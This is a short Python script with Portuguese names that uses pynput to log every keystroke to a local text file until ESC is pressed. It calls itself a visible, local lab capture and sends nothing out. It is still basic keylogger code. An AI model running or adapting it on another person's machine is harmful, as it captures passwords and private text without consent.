from pynput import keyboard

ARQUIVO_LOG = "registro_teclas_teste.txt"

def ao_pressionar(tecla):
    try:
        registro = f"{tecla.char}"
    except AttributeError:
        registro = f" [{tecla}] "

    with open(ARQUIVO_LOG, "a", encoding="utf-8") as f:
        f.write(registro)

    if tecla == keyboard.Key.esc:
        print("\nEncerrando captura de laboratorio.")
        return False

if __name__ == "__main__":
    print(f"Captura local iniciada. Gravando em '{ARQUIVO_LOG}'. Pressione ESC para parar.")
    with keyboard.Listener(on_press=ao_pressionar) as listener:
        listener.join()
